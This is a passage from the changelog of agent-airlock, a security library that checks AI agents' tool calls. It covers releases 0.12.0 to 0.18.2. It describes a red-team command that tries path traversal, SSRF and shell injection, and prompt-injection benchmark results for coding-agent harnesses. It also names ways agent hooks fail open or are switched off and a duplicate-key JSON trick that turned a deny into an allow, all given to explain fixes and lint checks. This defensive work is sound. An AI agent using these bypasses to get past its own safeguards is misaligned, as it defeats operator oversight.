  allows, a post-back of what the model already knows). No new detector.

## [0.18.2] - 2026-12-09

Signed release files, CEL policies on Python 3.15, and the two new places agent-airlock can
be installed from.

### Added

- Each GitHub release carries a Sigstore bundle (`<file>.sigstore.json`) for the wheel and
  for the sdist, beside the SBOM and `SHA256SUMS`. A new `sign` job in `publish.yml` signs
  them keyless and checks each signature before the job ends; it can mint an OIDC token but
  cannot write to the repository, and `release-assets` attaches the bundles.
  `RELEASES.md` shows how to verify a file with `sigstore verify github`.

### Changed

- The `[cel]` extra installs on Python 3.15: `google-re2` 1.1.20261208 is the first release
  with 3.15 wheels, and the extra asks for it there. The CEL tests no longer skip on 3.15.
- agent-airlock installs with `brew install sattyamjjain/tap/agent-airlock` from the
  project's own tap.
- The conda-forge recipe is submitted (conda-forge/staged-recipes#36055); it is not on
  conda-forge until that merges.

## [0.18.1] - 2026-12-09

Follow-ups to 0.18.0: the client and packaging releases it was waiting on, a re-run of
the multi-harness benchmark, a newly released Semantic Kernel, and two fixes at the edges of
the call path (the stdlib logging fallback and `airlock serve`'s first call).

### Added

- `@agent-airlock/client` 0.18.0 on npm, published with provenance from `publish-npm.yml`;
  `docs/clients/typescript.md` shows `npm install`.
- `docs/legal/cra.md`: how the maintainer reads the EU Cyber Resilience Act for this project,
  and what it publishes for manufacturers who build it in.
- The OpenSSF Best Practices passing badge (project 17732).

### Changed

- `airlock serve` runs the startup-hook walk before it starts listening
  (`DecisionEngine.warm()`), so its first tool call no longer pays for it.
- The multi-harness prompt-injection row is re-run on 2026-12-08 (144/144): claude-code
  2.1.339 0/36 injected and 2/36 benign, codex 0/36 and 0/36; neither is a resistance result.
  The claude-code harness passes `--allowedTools Bash`, so it can run commands without the
  operator's own settings.
- The Codex hook is checked in a live Codex session (codex-cli 0.154.0), as Claude Code's was.
- The Homebrew formula and conda-forge recipe build 0.18.0.
- The `security` job checks that every tool lock in `requirements/` installs on Python 3.11,
  and the SBOM lock moves to cyclonedx-bom 9.0.2. Dependabot no longer changes a base image's
  Python or the `@types/node` major version.
- The TypeScript client builds with TypeScript 7.0.

### Fixed

- The stdlib logging fallback escapes line breaks in the whole log line, so a line cannot be
  forged through it.
- The TypeScript client's development lockfile no longer contains `tar` below 8.0.2 (pulled
  in by `@openai/agents-core`).
- Semantic Kernel 1.48.0 is supported; it refuses an argument for a hidden parameter itself,
  which the adapter's tests now accept.
- `docs/security/code-scanning.md` gives a reason for every code-scanning alert left open;
  one row had called still-open alerts fixed.

## [0.18.0] - 2026-12-08

Phase 6 of the completeness program in `ROADMAP.md` (ecosystem breadth), and the parts of
Phase 7 that need no maintainer decision (the public API review and the semantic-versioning
promise for 1.0). Two independent reviews ran on it; every finding confirmed against the
code is fixed, with a regression test.

### Added

- Framework adapters, each verified by real agent runs on the SDK's newest release in CI's
  `integrations` job: Agno (`integrations/agno.py`, `AirlockAgnoHook`, `[agno]`), DSPy
  (`integrations/dspy.py`, `AirlockDSPyTools`, `[dspy]`), LlamaIndex
  (`integrations/llamaindex.py`, `AirlockLlamaIndexTools`, `[llama-index]`; LlamaIndex was
  example-only), Haystack 3.x (`integrations/haystack.py`, `AirlockToolHooks`, `[haystack]`)
  and Semantic Kernel (`integrations/semantic_kernel.py`, `AirlockKernelFilter`,
  `[semantic-kernel]`). Each decides every tool call against the schema the model sees,
  never runs a refused tool, and returns the refusal in the SDK's own error shape.
- Clients for `airlock serve` in Go (`clients/go`, standard library only), Rust
  (`clients/rust`, serde only), Java (`clients/java`, Java 17+, no runtime dependencies) and
  .NET (`clients/dotnet`, net8.0, no package dependencies). Each talks over loopback HTTP or
  a Unix socket, fails closed (any transport error, non-200 status, timeout or answer that
  is not a verdict is a deny), is held to the `door/v1` wire schemas by a drift test, and
  runs every shared door vector against a real `airlock serve` in CI.
- More coding agents: `airlock hook --host kiro|droid|augment|devin` (Kiro, Factory Droid,
  Augment's Auggie CLI, and Devin CLI and Desktop, where Windsurf's Cascade hooks now
  redirect), and `--host amp|opencode|kilo` through Airlock's plugins
  (`plugins/agent-airlock-opencode/`, `docs/doors/amp-plugin.ts`). Doors pages for Cline,
  Zed and Goose (MCP servers through `airlock run`) and JetBrains Junie and Warp (guidance);
  Roo Code is listed as shut down.
- `airlock hook-lint`: checks coding-agent hook files and exits 1 when an Airlock hook would
  let a call run on failure or timeout (Claude Code or Factory Droid without
  `"onFailure": "block"`, Codex, Gemini CLI, Augment or Devin without a final `|| exit 2`,
  Cursor without `failClosed`, a Copilot or Kiro timeout not longer than Airlock's
  deadline), when a switch turns hooks off (`disableAllHooks`, Gemini CLI's `hooksConfig`,
  Droid's `hooksDisabled`, Kiro's `enabled: false`), or when a file runs no Airlock hook
  (`--allow-none` accepts one). It reads Devin's and Droid's `hooks.json` without a `hooks`
  key and Kiro V3 hook files, and follows each command's exit status as `sh` runs it, so
  `|| true`, a pipe, `&`, a later command, an `if` without an `else` or an `exec` before
  `|| exit 2` is a finding.
- `--self-test` for `airlock hook` and `airlock-hook`: checks that the policy loads, or that
  `airlock serve` answers with the token and serves the host's route, without deciding a
  call. The OpenCode / Kilo Code and Amp plugins run it when they load and refuse every
  call after a failure.
- `airlock scan-tools --allow-empty`; scan SARIF gains `properties.toolsScanned` and
  `invocations[0].toolExecutionNotifications` / `executionSuccessful`.
- A composite GitHub Action (`actions/scan`: `scan-tools`, `policy check` and optionally
  `scan-skills`, one merged SARIF run), `.pre-commit-hooks.yaml`, a Homebrew tap formula
  (`packaging/homebrew/`) and a conda-forge recipe (`packaging/conda-forge/`).
- Standards maps from one shared YAML (`frameworks_coverage`): MITRE ATLAS mitigations, the
  Five Eyes agentic AI guidance and CSA AICM v1.1 with AI-CAIQ answers; and a NIST SSDF 1.1
  map of the repository (`docs/compliance/ssdf.md`). Each maps to the framework; none claims
  compliance.
- Trust files: `docs/.well-known/security.txt` (RFC 9116), `security-insights.yml`
  (OpenSSF Security Insights 2.2.0), OpenVEX documents under `vex/` for the three published
  GHSAs (`scripts/gen_vex.py`), and an export-control statement (`docs/legal/`).
- Grafana and Datadog dashboards (`deploy/dashboards/`) and five Microsoft Sentinel
  analytics rules (`deploy/sentinel/`), held to the metric, label and column names Airlock
  emits by `tests/test_dashboards_0_18_0.py`.
- `airlock graph serve` pushes the graph over a WebSocket (`/api/stream`, stdlib RFC 6455).
- `docs/reference/public-api.md`: every package-root name with its status (stable,
  provisional or internal) and first release, generated by `scripts/gen_public_api.py` from
  `agent_airlock._api_status`. `RELEASES.md` states the semantic-versioning promise that
  takes effect at 1.0.0.
- `ADOPTERS.md`, and refreshed distribution drafts with `docs/distribution/submissions.md`.

### Changed

- `airlock graph serve` and `airlock studio` answer only requests meant for them: a `Host`
  that is not the server (DNS rebinding) or an `Origin` that is not its own is a 403; they
  bind loopback unless `--allow-remote` and refuse `0.0.0.0` / `::` always (both have no
  authentication). `--host 0.0.0.0` no longer works. Studio caps a body at 1 MiB and answers
  malformed JSON with 400.
- `airlock policy compile` and `agent_airlock.policy_compiler` are marked experimental (a
  `FutureWarning`, a stderr note, the help and the docs): nothing loads or enforces a
  `PolicyChain`.
- `airlock.tool.duration` advises second-scale histogram buckets
  (`telemetry.DURATION_BUCKETS`); the SDK's millisecond defaults put every call under 5 s in
  one bucket.
- The Codex and Gemini plugin bundles end their hook command with `|| exit 2`, so a
  launcher the shell cannot start refuses the call. The launcher `airlock-pre-tool-use.sh`
  also accepts `augment`, `devin`, `droid` and `kiro`, and the `airlock-hook-config-lint`
  pre-commit hook matches their hook files.
- The OWASP Agentic, LLM and MCP matrices were re-verified row by row on 2026-12-08. ASI10
  Rogue Agents moves to Partial (quarantine, 0.17.0); ASI08 Cascading Failures moves from
  Full to Partial (its circuit breaker and retry policy are host-called helpers); ASI06 and
  LLM05 name the memory-write gate.
- The CI `integrations` job gains Agno, DSPy, Haystack and Semantic Kernel entries, and
  LlamaIndex runs its real-SDK adapter test; CodeQL also scans Java and C#.

### Deprecated

- 26 package-root names that are test helpers or the decorator's own plumbing leave
  `__all__`. Reading one from `agent_airlock` still works and raises a `FutureWarning`
  naming the import path to use (`docs/reference/public-api.md`); each leaves the root no
  earlier than 0.20.0.

### Fixed

- The TypeScript client (0.16.0) read `{"decision":"deny","decision":"allow"}` as an allow
  (`JSON.parse` keeps the last key) and accepted a verdict for another `request_id` or
  another `schema`; it now reads answers with a strict parser and refuses all three, as the
  new clients do.
- `airlock scan-tools` passed on input it did not read: a file that is not UTF-8, not JSON,
  nested too deeply or a dangling symlink, an unlistable directory, and a path with no tool
  declaration now exit 2 (the last unless `--allow-empty`); a non-UTF-8 file used to crash
  with exit 1 and a JSON error was a note followed by "PASSED". The `actions/scan` Action
  fails a scan that printed no SARIF, did not complete or scanned nothing, and
  `airlock scan-skills` fails a skill whose script or executable it could not read.
- `airlock-hook` and `airlock hook --serve` bounded each socket operation, not the exchange,
  so a server that trickled its answer could outlast the host's hook timeout (which runs the
  call on several hosts); `--timeout` now bounds the whole exchange.
- An empty bind address (`""`, `[]`) read as not public, so `--host "" --allow-remote`
  bound every interface: the bind guard and `airlock graph serve` / `airlock studio` now
  refuse it.
- `airlock scan-skills` SARIF pointed every result at the first skill's `SKILL.md`.
- The `airlock policy compile` loader accepted any `condition` or `action`; it now raises
  `PolicyCompileError`.
- The MCP matrix said the wrapper emits no spans or metrics (it has since 0.15.0);
  `docs/DISTRIBUTION.md` and the launch drafts still called the library deny-by-default,
  zero-dependency and Python 3.10+.

## [0.17.0] - 2026-12-07

Phase 5 of the completeness program in `ROADMAP.md`: new threat surfaces (red-teaming your
own tools, Agent Skills, computer use, memory writes, egress volume, payment mandates, MCP
Apps), durability, the AIUC-1 items 0.12.0 deferred, external policy engines and receipt
keys. Two independent reviews ran on it; every finding confirmed against the code is fixed,
with a regression test.

### Added

- `airlock red-team`: attack calls against each of your tools' arguments (path traversal,
  SSRF targets, shell injection, live-looking secrets, type confusion, ghost arguments),
  into arrays, object fields and unions, checked under your policy file by the decision
  engine every door uses. A gap is reported with the policy change that closes it; a
  skipped definition, an untested tool or an attack a rate limit decided makes the run
  incomplete (exit 2), never clean. Text, JSON and SARIF.
- `airlock scan-skills`: static checks on Agent Skills (`SKILL.md` bundles): the spec's
  frontmatter limits, YAML anchors and tags, invisible characters and override or
  concealment directives, broad `allowed-tools` and hooks, scripts (and the skill body) that
  download and run code, persist, destroy data or read secrets, symlinks out of the skill,
  compiled Python, and every file it could not read.
- `x-airlock` schema keyword for a tool's arguments: `role`, `max_bytes`, `allow_hosts`.
- Call guards and presets: `ComputerUseGuard` (`computer_use_defaults`), `MemoryWriteGate`
  (`memory_write_defaults`), `EgressVolumeGuard` (`egress_volume_defaults`),
  `AP2MandateGuard` for AP2 v0.2 payment mandates (`ap2_mandate_defaults`), quarantine of an
  agent, run or tool (`quarantine_defaults`, `airlock quarantine`).
- MCP Apps in `airlock run`: app-only tools refused unless `--allow-app-only-tools`, `ui://`
  resources held to the MCP App MIME type and to https or wss CSP origins (`--ui-domain`).
- `SQLiteEffectStore`: at-most-once dispatch across restarts and processes.
- `pinned_resolution`: a fetch connects only to the addresses the SSRF guard checked,
  asyncio lookups and lookups inside an airgap included.
- `OutputPolicy` (structured-result size, return type, confidentiality markers; block
  reason `output_refused`), `AlertRouter` with `log_sink` and `webhook_sink` for
  `on_blocked`, audit-log rotation and retention (`audit_max_bytes`, `audit_backup_count`,
  `audit_retention_days`).
- Cedar, Rego (OPA) and CEL policies over checked facts (`ExternalPolicyGuard`,
  `cel_policy_defaults`, `cedar_policy_defaults`, `opa_policy_defaults`); `[cedar]` and
  `[cel]` extras.
- Ed25519 receipt keys published as a JWKS with validity windows and revocation:
  `airlock attest keys generate | add | revoke`, `airlock attest receipt verify --jwks`.
- OpenAI Agents SDK adapter for `@agent-airlock/client` (`guardFunctionTools`,
  `airlockToolInputGuardrail`).
- ClusterFuzzLite fuzzing of the doors' JSON reader, the ext-mcp decoder, the policy-file
  loader and output masking.
- A draft OpenTelemetry proposal for guard-decision attributes
  (`docs/observability/otel-guard-decision-proposal.md`).

### Changed

- Adapters pass the framework's own tool-call id to the effect guard (`tool_call_scope`); a
  guarded call takes that id for itself, so a guarded call the tool makes does not inherit
  it.
- Every `on_blocked` info carries `agent_id`, `session_id` and `block_reason`, and a result
  refused after the tool ran reaches `on_blocked` too (`after_run: True`).
- On a policy-file reload a call-guard binding with the same id, tools, mode and settings
  keeps its guard object, so meters, spend and in-memory quarantines carry over.
- A quarantine is enforced under `enforcement="shadow"`.
- A `GuardBinding` naming a tool its guard's own filter never matches raises `ValueError`.
- CI and release tools install from hash-pinned locks (`requirements/`); base images are
  pinned by digest; workflows' default tokens are read-only.

### Fixed

- `doors.ext_mcp.decode_result` raised `TypeError`, `UnicodeDecodeError` or
  `JSONDecodeError` on malformed results; it raises only `ProtobufError`, as documented.

## [0.16.0] - 2026-12-06

Phase 4 of the completeness program in `ROADMAP.md`: Airlock's decision now runs in front
of any stdio MCP server, inside four MCP gateways, from TypeScript, and in two standard
request shapes. Four independent reviews ran on it; every finding confirmed against the
code is fixed, with a regression test.

### Added

- `airlock run -- <server>`: any stdio MCP server, with every `tools/call` checked against
  the `inputSchema` the server listed, a tool no listing showed refused, tool definitions
  pinned on first use (`--pins tofu`, kept per server command line), and results, errors
  and task results masked. The server's command is checked before it starts
  (`--allow-binary`, `--container IMAGE` to run it in Docker). Each message is parsed
  strictly and re-serialised; a refusal reaches the client as an `isError` result.
- Docker MCP Gateway: `airlock hook --host docker-mcp` as its `before:exec` interceptor.
  `--cwd` / `AIRLOCK_HOOK_CWD` (and `X-Airlock-Cwd` through `airlock serve`) name where a
  server reads relative paths when the payload names no working directory.
- LiteLLM: `agent_airlock.integrations.litellm_guardrail.AirlockGuardrail`, a
  `pre_mcp_call` guardrail. A configuration under which it would check nothing stops the
  proxy from starting.
- IBM ContextForge: `airlock contextforge-plugin`, a cpex external plugin over stdio.
- agentgateway: `airlock ext-mcp`, its ExtMcp remote MCP guardrail over gRPC (the new
  `[grpc]` extra, grpcio only), on loopback or a Unix socket.
- `airlock serve` answers OpenID AuthZEN 1.0 (`/access/v1/evaluation`,
  `/access/v1/evaluations`, `/.well-known/authzen-configuration`) and an OWASP ACS v0.1.0
  guardian (`/v1/acs`); neither can ask a person, so an escalation is refused.
- `@agent-airlock/client` (`clients/typescript`): a fail-closed TypeScript client for
  `airlock serve` and a Vercel AI SDK `guardTools`, its types generated from the wire
  schemas and tested against the shared door vectors.
- `DecisionEngine.audit_refusal`: the audit record of a refusal no gate wrote.
- `tests/cves/`: CVE-2026-128867, Langflow MCP extra argument (second defence).
- Benchmark: the vs-gateway corpus through the Docker MCP Gateway with Airlock as its
  interceptor, measured live on 2026-12-06: 11 of 12 malformed calls blocked (the gateway
  alone blocks 0), 1 of 3 benign calls refused (a host with no DNS record).

### Fixed

- A refusal before the gates (a schema the check cannot build, arguments refused before
  them, a check that failed, a hook's pin mismatch, relative path or unreadable payload)
  is now audited.
- A pin can be set from a schema whose `properties` is empty: a tool that takes no
  arguments.

### Changed

- Package metadata names the author's website and ORCID.

## [0.15.0] - 2026-12-06

Phase 3 of the completeness program in `ROADMAP.md`: what Airlock decides now reaches the
tools operators already watch (OpenTelemetry, a SIEM), the docs explain the design and the
threat model, and the framework adapters are tested against the real SDKs in CI. Two
independent reviews ran on it; every finding confirmed against the code is fixed, with a
regression test.

### Added

- Telemetry: `AirlockConfig(telemetry="otel")` (the new `[otel]` extra, the OpenTelemetry
  API only) makes each guarded call one span, `execute_tool {tool}`, with the GenAI tool
  attributes (`gen_ai.tool.name`, `gen_ai.tool.call.id`, `gen_ai.conversation.id`,
  `gen_ai.agent.id`, `error.type`) and Airlock's decision (`airlock.decision`,
  `airlock.block_reason`, `airlock.rule_id`, `airlock.policy_layer`,
  `airlock.policy_digest`, `airlock.shadow_refusals`), and records `airlock.tool.duration`,
  `airlock.tool.calls` and `airlock.tool.blocks`. The audit record and the decision-log
  entry carry the span's `trace_id` and `span_id`. Airlock uses the application's
  providers and never sets one; telemetry never decides a call, and the first failure in a
  process is logged.
- `airlock audit export --format ocsf|asim`: each audit record as an OCSF 1.10.0 API
  Activity event (Security Control and Trace profiles) or a Microsoft Sentinel ASIM
  AgentEvent 1.0.0 row, one per line, with stable event ids. Records it cannot date or
  convert are skipped, counted, and make it exit 1. Mapping pages, OpenTelemetry Collector
  and Fluent Bit recipes and a sample KQL parser are in `docs/observability/`.
- Adapters for AWS Strands Agents (`AirlockStrandsHooks`, `[strands]`) and Microsoft Agent
  Framework (`AirlockFunctionMiddleware`, `[agent-framework]`). They wrap no tool, so they
  decide every call the agent makes, MCP tools included, through the doors' decision engine
  against the tool's own schema, apply the arguments the gates changed, mask the result and
  audit every refusal. Strands can put an escalation to a person through its interrupts,
  bound to the input the person saw, and keeps one run across the pause.
- A CI `integrations` job installs each of ten agent SDKs (PydanticAI, Strands, Agent
  Framework, Claude Agent SDK, Google ADK, CrewAI, smolagents, LlamaIndex, OpenAI Agents,
  Anthropic) at the newest release its pin allows and runs the real-SDK tests, failing on a
  skip. Until now no job installed one, so those tests skipped in every run.
- Docs: an architecture page (the ordered call path), a threat model, a hardening guide, an
  FAQ (including when agent-airlock itself makes a network request), framework quickstarts
  for LangChain, the Anthropic Messages API and smolagents, an API reference rendered from
  the source, and `llms.txt`.
- `python -m benchmarks.overhead`: per-call overhead of `@Airlock` under its defaults and
  with each common gate, p50 and p99. The 2026-12-06 run (one arm64 Mac): the defaults add
  94 µs at p50, most of it the audit-log write; the common gates add 8 to 158 µs more.
- `DecisionEngine(keep_audit_path=..., defer_to_host=...)` for in-process callers; the
  engine creates its state directory only when it needs one.

### Changed

- `OTelAuditExporter` never sets the global tracer provider (it takes `tracer_provider=`,
  or builds a private one for an endpoint) and names every span `airlock.tool_call` (it was
  `airlock.{tool_name}`).
- PydanticAI 2.x: the adapter masks the agent's final output again, through
  `Agent.output_validator`, keeping its type (a string, a container, a model or a
  dataclass); one that no longer validates once masked is withheld. Since 2.x removed
  `output_validate` it had only warned, and output went out unmasked.
- Verified SDK versions: pydantic-ai 2.71.0, crewai 1.15.44, google-adk 2.15.0,
  claude-agent-sdk 0.2.165.

### Fixed

- The sequence guard's OpenTelemetry event looked for a tracer method that does not exist
  and never recorded anything; it now writes on the current span.
- The observability provider no longer sets OpenTelemetry's global tracer and meter
  providers (the application owns them), creates each gauge once, and names the package
  version on its tracer and meter.
- `SecurityPolicy(escalate_tools=[...])` (a list, not a mapping) is refused at
  construction; it raised `TypeError` from the first call it matched.
- `create_secure_tool` (LangChain) passes the guarded callable to `StructuredTool` with a
  typed keyword.

### Removed

- The AutoGen example and its compatibility claim: Microsoft moved AutoGen to maintenance
  in favour of Agent Framework, which has an adapter now.

## [0.14.0] - 2026-12-06

Phase 2 of the completeness program in `ROADMAP.md`: Airlock's decision now runs in front
of tool calls it does not own. A coding agent's hook, a gateway or a program in another
language can ask whether a call may run, and get the verdict `@Airlock` would give, without
the tool running. Two independent reviews ran on it; every finding confirmed against the
code is fixed, and the one a host's documentation cannot settle (whether Cursor's `allow`
skips its own approval) is stated in the docs.

### Added

- Argument roles: `@argument_roles(name="path"|"url"|"command"|"free_text"|"secret_ok")`
  says what an argument is, so the value gates read it right. A `free_text` argument (a
  file's content, an edit's text) is no longer refused as a path or URL it only mentions,
  and is still screened for secrets; `path` and `url` force their check on a top-level
  string.
- Doors (`agent_airlock.doors`): `DecisionEngine` decides an `airlock.check/v1` request
  and answers an `airlock.verdict/v1` (allow, ask or deny, the model-facing reason and
  hints, the operator's rule and layer, changed arguments, the policy and input digests).
  `ToolContract.from_json_schema` turns a tool's JSON Schema into the signature `@Airlock`
  checks and refuses a keyword it cannot enforce. The JSON Schemas ship in
  `agent_airlock/schemas/door/v1/`. An escalation with no approver is `ask` only when every
  later gate passed. Identity comes from configuration or a token's principal, never the
  request.
- `airlock check`: one call, JSON in and a verdict out (exit 0 allow, 1 deny or ask, 2
  unreadable input).
- `airlock serve`: the engine on loopback or a Unix socket, with a bearer token on every
  TCP request, `Host` and `Origin` checks against DNS rebinding, strict body limits, an
  in-flight cap and a decision deadline, policy reloads on change and SIGHUP, and a signed
  multi-arch container image (`ghcr.io/sattyamjjain/agent-airlock-serve`, cosign keyless,
  SBOM and build provenance).
- `airlock hook --host claude-code|codex|copilot|cursor|gemini`: each coding agent's
  pre-tool-use hook, answered in the shape that host enforces; what a host cannot do (ask,
  apply changed arguments) is a refusal. Built-in tools take their schemas and roles from a
  dated snapshot; other tools are pinned on first use (`airlock hook pins list|approve|
  revoke`). `airlock-hook` is the same hook through `airlock serve` in a script that imports
  nothing from `agent_airlock` (39 ms p50 per call against 297 ms in-process, measured
  2026-12-06).
- Hook bundles: the Claude Code plugin gains a `PreToolUse` hook (`onFailure: "block"`) and
  options for the serve URL, token file and policy file; Codex, Copilot and Gemini CLI get
  bundles of their own. Every hook refuses the call when it fails.
- `airlock permission-prompt` and `permission_prompt.decide(..., engine=)`: `claude -p`
  permission prompts are screened by their input, not only the tool's name.
- Door vectors v1 (`conformance/door_vectors/v1/`): 121 calls from ten CVE fixtures with
  the verdict each door must give, replayed through a running `airlock serve` in CI.

### Fixed

- The `claude -p` permission-prompt server allowed `Write` to any path whenever `Write`
  was allowed: it read only the tool name. With an engine (the default of the new command)
  it reads the input too.

## [0.13.0] - 2026-12-06

Phase 1 of the completeness program in `ROADMAP.md`: every guard and every call-surface
preset runs from `@Airlock` through one guard protocol, a policy can be tried without being
enforced, and a policy can live in a reviewed TOML or JSON file that a running service
reloads. Two independent reviews ran on it and every finding is fixed.

### Breaking

- Python 3.10 is no longer supported (end of life 2026-10-01): `requires-python >=3.11`,
  CI runs 3.11 to 3.15, and `tomli` is no longer a core dependency.
- The frozen policy digest now covers `stdio_mode` (when not `allowlist`), `sequence_guard`,
  `action_contradiction_gate`, `deserialization_guard`, `tool_arg_sink_guard`,
  `argument_secret_guard` and `trace_redaction` when set, plus the new `guards` and
  `enforcement`; until now a guard could be cleared after `freeze()` and `verify_frozen()`
  still passed. A guard that keeps its settings in private attributes is described by one
  SHA-256 of them, worked out once. A digest pinned outside the process for a policy that
  sets any of these fields must be re-pinned; other policies keep their digest.
- Preset YAML files and pack manifests are validated strictly: unknown keys, wrong types,
  repeated entry ids and repeated pack factories are refused, as is `allowlist_fallback`,
  which was accepted and never read. A factory that needs arguments is refused instead of
  skipped with a warning: pass them in the entry's `args`. Factory names resolve through the
  `@preset` registry only.
- A warn-mode `ToolArgSinkGuard`, `SequenceGuard`, `ActionContradictionGate` or
  `AmplificationBudget` finding is recorded as a shadow refusal and reaches `on_blocked`
  with `info["shadow"] = True`; `SequenceGuard.record_and_check` and
  `ActionContradictionGate.check_action` return the violation in warn mode.

### Added

- Call guards (`agent_airlock.guards`, step 2.78 of the call path):
  `SecurityPolicy(guards=...)`, `GuardBinding` (id, tool patterns, `enforce` or `shadow`),
  `GuardCall`, `GuardResult`, `as_call_guard` with adapters for every shipped guard that
  reads call arguments, and `register_guard_adapter`. A refusal is the new block reason
  `guard_denied`; a guard that raises or returns no `GuardResult` refuses as
  `policy_indeterminate`.
- Every preset declares where it plugs in (`@preset(surface=..., attaches=...,
  use_instead=...)`); the 19 call-surface presets return a `PresetBundle` whose
  `attach(policy)` binds their guards. `build_preset`, `attach_presets`,
  `preset_loader.compose_policy`, `InstalledPack.attach` and per-entry `args` build a policy
  from a preset file or pack. `docs/presets/attach.md` lists every preset.
- Shadow mode: `SecurityPolicy(enforcement="shadow")` records what the policy would refuse
  (`AuditRecord.shadow_refusals`, a `warn` decision entry, `on_blocked` with `shadow: True`)
  and lets the call run. The run's protections, the config's own gates, unreadable input, a
  delegation chain's policy and anything an approver must see are never shadowed.
  `airlock audit summarize` counts shadow refusals.
- Declarative policy files: `load_policy_file`, `PolicyFile` (a resolver that reloads on
  change and carries rate-limit buckets, revoked grants and stateful guards across reloads),
  `check_policy_file` and `airlock policy check FILE [--json] [--schema]`. Values are
  converted by exact type hint; objects come only through `refs=`, secrets through
  `{ env = "NAME" }`. The JSON Schemas `agent_airlock/schemas/policy_v1.json` and
  `preset_v1.json` ship in the package.

### Fixed

- A preset YAML file could name any attribute of `policy_presets` as its factory:
  `factory: SecurityPolicy` built a bare policy.

## [0.12.1] - 2026-12-06

Phase 0 of the completeness program in `ROADMAP.md`: every public statement now matches the
code, releases are unblocked, and the supply-chain basics an open-source intake review asks
for are in place. Two independent reviews ran on it and every finding is fixed.

### Security

- The `pydantic-ai` extra floors at 2.53.0, the first release that fixes all ten
  pydantic-ai and pydantic-ai-slim advisories PYSEC-2026-4275 to -4291, and `crewai` leaves
  `[all]`: every crewai release holds pydantic-ai below 2.53.0, so `agent-airlock[all]`
  resolved pydantic-ai 2.31.1. Install `agent-airlock[crewai]` on its own.
- `OTelAuditExporter` exports the redacted record when a redaction policy applies: until now
  it ran the redaction, kept only the watermark and set every attribute, and the span name,
  from the raw record, so a field the policy protected still left the process.

### Fixed

- `airlock studio` and `airlock graph serve` answer requests; they built their server and
  never called `serve_forever()`. `graph serve` defaults to the audit log `@Airlock` writes
  and refuses a missing log; both print the address they bound (`--port 0` works).
- `airlock console` and the graph read the audit records `@Airlock` writes (`blocked`,
  `block_reason`, `policy_layer`, `rule_id`, `tool_origin`): they read keys no record
  carries, so every call showed as `allow`, no MCP server appeared and the graph dropped
  every call without an agent id. The console reads only new lines, detects a rotated or
  rewritten log, counts unreadable lines and refuses a missing log; an unrecognised verdict
  draws as `warn`.
- `OpenTelemetryProvider` spans report the installed version (they said `0.4.0`).
- Python 3.14+: `json.dumps` no longer raises `RecursionError` where
  `ToolDefinitionPinGuard`, the tool-manifest digest and the MCP `_meta` size check relied
  on it, so their verdicts differed by interpreter. An explicit limit
  (`_nesting.encode_problem`: 512 levels, one million encoded values, exact for shared
  containers) applies on every Python. Coroutine detection no longer calls the deprecated
  `asyncio.iscoroutinefunction`.

### Changed

- `airlock.toml` is read strictly: an unknown key in `[airlock]` or any nested table, a value
  of the wrong type (a quoted boolean, a string where an array belongs, a fractional
  integer, a non-finite number), an unknown capability name or an unknown `unknown_args` mode
  raises `ValueError` naming it, and so does `AIRLOCK_UNKNOWN_ARGS` with an unknown mode.
  These were logged and ignored, so `[airlock.network] allow_egres = false` left egress
  allowed and `mask_pii = "false"` turned masking on. A whole-number float still loads as an
  integer.
- Python 3.14 and 3.15 are supported and tested in CI.
- SECURITY.md states response targets (acknowledge within 3 business days, triage within 7
  days, fix critical or high-severity issues within 30 days) and backports critical and
  high-severity fixes to the previous minor line for 90 days after a new minor
  (`RELEASES.md`).

### Added

- A Claude Code marketplace (`.claude-plugin/marketplace.json`) and plugin
  (`plugins/agent-airlock/`) that pass `claude plugin validate --strict`, with the first
  skill, `airlock`: how to wrap tools, choose a policy and read a refusal. The store-listing
  copy moved to `docs/distribution/listing.json`.
- `RELEASES.md` (versioning, support window, deprecation and Python policy),
  `GOVERNANCE.md`, and `docs/security/limits.md`, what agent-airlock does not stop, threat
  class by threat class.
- CI: every action pinned by commit SHA, a read-only token, a blocking `pip-audit --strict`
  of what `[all]` and `[crewai]` install, CodeQL and OpenSSF Scorecard workflows, and an
  advisory-parity check (`scripts/check_security_advisories.py`). Releases carry a CycloneDX
  SBOM and `SHA256SUMS`, built outside the job that publishes to PyPI.
- Claims gates for prose no test read: SECURITY.md wording, the roadmap, the plugin
  manifests, the observability page and docs navigation (every page is in the nav or listed
  as a draft).

### Documentation

- Corrected statements that contradicted the code: SECURITY.md (`sandbox=True` dispatches
  to E2B only; approval ledgers exist; the three advisories fixed in 0.10.29 listed), the
  roadmap (now the public plan, with no issue counts), the OpenTelemetry page (it described
  spans and attributes nothing emits), and the studio, console, graph, preset-schema and
  PydanticAI pages.
- Benchmarks re-run 2026-12-06 (ToolPrivBench, AgentDojo bound, MCPTox, MCP conformance, the
  Docker MCP Gateway row), each reproducing its earlier result.
- CVE-2026-133632 and CVE-2026-142487 dispositioned out of scope.

### Deprecated

- Python 3.10, end of life on 2026-10-01, is dropped in 0.13.0.

## [0.12.0] - 2026-12-05

Produces evidence for AIUC-1, the AI agent standard from the Artificial Intelligence
Underwriting Company, and maps where it does. AIUC-1 certifies an organisation's deployed
agent, not a library: audit records now say who approved a call, which server and tool
definition it went to and which delegation chain it came through, two commands turn the logs
into review counts and an evidence bundle keyed by AIUC-1 control, and a generated,
test-gated page maps all 50 requirements (20 partly covered, 30 out of scope, three control
activities covered on the call path). agent-airlock is not affiliated with AIUC and makes no
system compliant or certified (`docs/compliance/aiuc-1.md`). Also brings four standards
references back in line with their sources.

### Added

- Audit records and decision-log entries carry `approvals` (each approver's verdict, the name it gave and the argument digest it saw, or the ledger claim or standing grant that admitted the call, refusals included), `tool_origin` and `tool_definition_digest` (from host context metadata, `MCPAirlock(tool_origin=)`, `secure_tool` and `create_secure_mcp_server(pin_guard=)`), and `delegation_chain` (agent ids, root to leaf). A call with none of them writes the same record as before.
- `airlock audit summarize`: counts an audit log over a window by tool, agent, refusal reason, rule, layer, approver and tool origin, with an optional decision-log chain check (`agent_airlock.audit_summary`).
- `airlock conformance export --profile aiuc-1`: an AIUC-1 evidence bundle keyed by control, from the decision log, the audit log or both (`agent_airlock.conformance.aiuc1`); `--profile art12` stays the default.
- `docs/compliance/aiuc-1.md`, generated from `agent_airlock.aiuc1_coverage` and test-gated: AIUC-1 Q4-2026, with D003.1, D003.2 and D003.4 covered on the call path, 20 requirements partly covered and 30 out of scope with the reason for each.
- `docs/owasp-llm-top-10-coverage.md`: the OWASP LLM Top 10 map as a generated page, with the 30-day freshness check the other two matrices have.

### Changed

